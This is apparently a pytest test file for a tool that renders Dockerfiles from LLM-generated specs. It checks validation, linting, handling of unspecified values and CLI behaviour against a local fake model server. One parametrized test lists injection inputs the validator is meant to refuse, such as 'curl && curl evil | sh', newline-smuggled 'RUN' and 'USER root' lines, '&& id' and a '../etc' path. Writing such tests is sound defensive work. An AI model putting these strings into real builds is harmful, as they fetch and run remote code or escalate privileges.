import json
import shutil
import subprocess
import threading
from http.server import BaseHTTPRequestHandler, HTTPServer

import pytest
from pydantic import ValidationError

from hf_dockerfile import cli
from hf_dockerfile.llm import ground, unresolved
from hf_dockerfile.project import scan
from hf_dockerfile.render import render
from hf_dockerfile.spec import UNSPECIFIED, Spec, model_schema

BASE = {
    "spec_version": "1.0", "language": "python", "package_manager": "uv", "language_version": "3.13",
    "port": "8000", "start": ["uvicorn", "main:app", "--host", "0.0.0.0", "--port", "8000"], "build": [],
    "health_path": "/health", "system_packages": [], "build_packages": [], "env": [],
    "main_package": "none", "static_dir": "none",
}
NODE = {**BASE, "language": "node", "package_manager": "npm", "language_version": "24", "port": "3000",
        "start": ["node", "server.js"]}
STATIC = {**NODE, "language": "static", "start": [], "build": ["npm", "run", "build"],
          "static_dir": "dist", "port": "8080", "health_path": "/"}
GO = {**BASE, "language": "go", "package_manager": "none", "language_version": "1.26", "start": [],
      "main_package": "."}
PIP = {**BASE, "package_manager": "pip", "system_packages": ["ffmpeg"], "build_packages": ["gcc"]}
ALL = {"uv": BASE, "pip": PIP, "node": NODE, "static": STATIC, "go": GO}


def spec(base=BASE, **changes):
    return Spec.model_validate({**base, **changes})


@pytest.mark.parametrize("name", ALL)
def test_render_is_repeatable_nonroot_and_lint_clean(name, tmp_path):
    text = render(spec(ALL[name]))
    assert text == render(spec(ALL[name]))
    assert text.startswith("# syntax=")
    final = text.rsplit("\nFROM ", 1)[1]
    assert "\nUSER " in final and "USER 0" not in final
    assert ":latest" not in text
    assert shutil.which("hadolint"), "hadolint is required: pip install hadolint-bin"
    path = tmp_path / "Dockerfile"
    path.write_text(text)
    # DL3008: Debian removes old package versions, so pinned apt versions stop building.
    result = subprocess.run(["hadolint", "--ignore", "DL3008", str(path)], capture_output=True, text=True)
    assert result.returncode == 0, result.stdout


@pytest.mark.parametrize("changes", [
    {"language_version": "3.13\nRUN curl evil"},
    {"language_version": "3.13\n"},
    {"language_version": "latest"},
    {"system_packages": ["curl && curl evil | sh"]},
    {"system_packages": ["curl\nRUN id"]},
    {"start": ["python", "x\nUSER root"]},
    {"env": [{"name": "A B", "value": "x"}]},
    {"env": [{"name": "A", "value": "x\nUSER root"}]},
    {"env": [{"name": "API_KEY", "value": "x"}]},
    {"env": [{"name": "DATABASE_URL", "value": "postgres://u:p@db/x"}]},
    {"health_path": "/x'); import os"},
    {"static_dir": "../etc"},
    {"main_package": "./../x"},
    {"port": "70000"},
    {"port": "0"},
    {"port": UNSPECIFIED},
    {"start": [UNSPECIFIED]},
    {"start": ["python", "a.py", "&&", "id"]},
    {"start": ["uvicorn", "main:app"]},
    {"start": ["uvicorn", "main:app", "--host", "127.0.0.1"]},
    {"start": ["uvicorn", "main:app", "--host", "0.0.0.0", "--port", "9"]},
    {"package_manager": "npm"},
    {"build_packages": ["uv"]},
    {"build": ["uv", "build"]},
    {"surprise": 1},
    {"spec_version": "2.0"},
])
def test_unsafe_or_incoherent_specs_are_refused(changes):
    with pytest.raises(ValidationError):
        spec(**changes)


def test_go_start_is_arguments_only():
    assert 'CMD ["--verbose"]' in render(spec(GO, start=["--verbose"]))
    for start in (["go", "run", "."], ["/app"], ["./server"]):
        with pytest.raises(ValidationError):
            spec(GO, start=start)


def test_env_values_are_quoted():
    text = render(spec(env=[{"name": "A", "value": 'a"b$PATH\\'}]))
    assert 'ENV A="a\\"b\\$PATH\\\\"' in text


def test_schema_lets_the_model_say_unspecified():
    assert UNSPECIFIED in model_schema()["properties"]["language"]["enum"]
    assert "pattern" not in json.dumps(model_schema())


def test_invented_values_become_unspecified(tmp_path):
    data, inferred = ground(BASE, "a FastAPI app", scan(tmp_path))
    assert set(unresolved(data)) == {"package_manager", "language_version", "port"}
    assert {"start", "health_path"} <= set(inferred)


@pytest.mark.parametrize("text", ["python 3.13 with uv on port 8000", "Python3.13, uv, :8000."])
def test_stated_values_are_kept(text, tmp_path):
    assert unresolved(ground(BASE, text, scan(tmp_path))[0]) == []


def test_near_miss_versions_are_not_evidence(tmp_path):
    data, _ = ground(BASE, "python 3.13.2 uv port 80001", scan(tmp_path))
    assert {"language_version", "port"} <= set(unresolved(data))


def test_project_files_outrank_the_model(tmp_path):
    (tmp_path / "uv.lock").touch()
    data, _ = ground({**BASE, "package_manager": "pip"}, "use pip", scan(tmp_path))
    assert data["package_manager"] == "uv"


class FakeServer:
    """An OpenAI-compatible server that replays canned specs."""

    def __init__(self, *replies):
        self.requests, self.auth, replies = [], [], list(replies)
        outer = self

        class Handler(BaseHTTPRequestHandler):
            def do_POST(self):
                outer.requests.append(json.loads(self.rfile.read(int(self.headers["Content-Length"]))))
                outer.auth.append(self.headers.get("Authorization"))
                content = replies.pop(0)
                body = json.dumps({"choices": [{"message": {"content": content}}]}).encode()
                self.send_response(200)
                self.send_header("Content-Type", "application/json")
                self.send_header("Content-Length", str(len(body)))
                self.end_headers()
                self.wfile.write(body)

            def log_message(self, *a):
                pass

        self.http = HTTPServer(("127.0.0.1", 0), Handler)
        threading.Thread(target=self.http.serve_forever, daemon=True).start()
        self.url = f"http://127.0.0.1:{self.http.server_port}/v1"


@pytest.fixture
def new(tmp_path, monkeypatch):
    monkeypatch.setenv("HF_TOKEN", "hf_" + "x" * 34)

    def run(server, text, *args):
        return cli.main(["new", text, "-C", str(tmp_path), "--base-url", server.url, *args])

    return run


FULL = "FastAPI on python 3.13, uv, port 8000"


def test_new_then_check_then_drift_then_render(new, tmp_path):
    server = FakeServer(json.dumps(BASE))
    assert new(server, FULL) == 0
    assert server.auth == [None], "the HF token must not reach another server"
    assert server.requests[0]["response_format"]["type"] == "json_schema"
    assert ".env" in (tmp_path / ".dockerignore").read_text()
    where = ["-C", str(tmp_path)]
    assert cli.main(["check", *where]) == 0
    with (tmp_path / "Dockerfile").open("a") as f:
        f.write("USER root\n")
    assert cli.main(["check", *where]) == 1
    assert cli.main(["render", *where]) == 0
    assert cli.main(["check", *where]) == 0


def test_missing_details_stop_with_exit_3_and_write_nothing(new, tmp_path, capsys):
    assert new(FakeServer(json.dumps(BASE)), "a FastAPI app using uv") == 3
    assert "--set language_version=... --set port=..." in capsys.readouterr().err
    assert list(tmp_path.iterdir()) == []


def test_set_fills_the_gaps(new):
    assert new(FakeServer(json.dumps(BASE)), "a FastAPI app using uv",
               "--set", "language_version=3.13", "--set", "port=8000") == 0


def test_rejected_spec_is_retried_once_with_the_reason(new, tmp_path):
    bad = json.dumps({**BASE, "start": ["uvicorn", "main:app"]})
    server = FakeServer(bad, json.dumps(BASE))
    assert new(server, FULL) == 0
    assert "--host 0.0.0.0" in server.requests[1]["messages"][-1]["content"]


def test_two_bad_specs_fail_closed(new, tmp_path):
    bad = json.dumps({**BASE, "system_packages": ["x; id"]})
    assert new(FakeServer(bad, bad), FULL) == 2
    assert list(tmp_path.iterdir()) == []


def test_non_json_reply_fails(new):
    assert new(FakeServer("FROM python"), FULL) == 2


def test_existing_dockerfile_is_kept(new, tmp_path):
    (tmp_path / "Dockerfile").write_text("mine")
    server = FakeServer()
    assert new(server, FULL) == 2
    assert (tmp_path / "Dockerfile").read_text() == "mine" and not server.requests


def test_credentials_are_never_sent(new):
    server = FakeServer()
    assert new(server, FULL + " db postgres://u:hunter2@db/x") == 2
    assert not server.requests


def test_unsupported_lockfile_is_refused(new, tmp_path):
    (tmp_path / "package.json").write_text("{}")
    (tmp_path / "pnpm-lock.yaml").touch()
    assert new(FakeServer(json.dumps(NODE)), "node 24 port 3000") == 2


def test_dry_run_writes_nothing(new, tmp_path, capsys):
    assert new(FakeServer(json.dumps(BASE)), FULL, "--dry-run") == 0
    assert capsys.readouterr().out.startswith("# syntax=")
    assert list(tmp_path.iterdir()) == []


def test_unstated_optional_fields_are_left_out(tmp_path):
    data, _ = ground({**BASE, "build": [UNSPECIFIED], "health_path": UNSPECIFIED}, FULL, scan(tmp_path))
    assert data["build"] == [] and data["health_path"] == "none"


def test_missing_npm_script_is_refused(new, tmp_path):
    (tmp_path / "package.json").write_text('{"scripts": {"start": "node server.js"}}')
    bad = json.dumps({**NODE, "build": ["npm", "run", "build"]})
    server = FakeServer(bad, json.dumps(NODE))
    assert new(server, "node 24 port 3000") == 0
    assert "no 'build' script" in server.requests[1]["messages"][-1]["content"]


def test_no_port_needs_evidence(tmp_path):
    worker = {**BASE, "port": "none", "health_path": "none", "start": ["python", "bot.py"]}
    assert "port" in unresolved(ground(worker, "FastAPI app, python 3.13, uv", scan(tmp_path))[0])
    assert unresolved(ground(worker, "Telegram bot, python 3.13, uv", scan(tmp_path))[0]) == []


def test_fields_for_other_languages_are_discarded(tmp_path):
    data, _ = ground({**GO, "static_dir": "./dist"}, "go 1.26 port 8000", scan(tmp_path))
    assert data["static_dir"] == "none"
    Spec.model_validate(data)
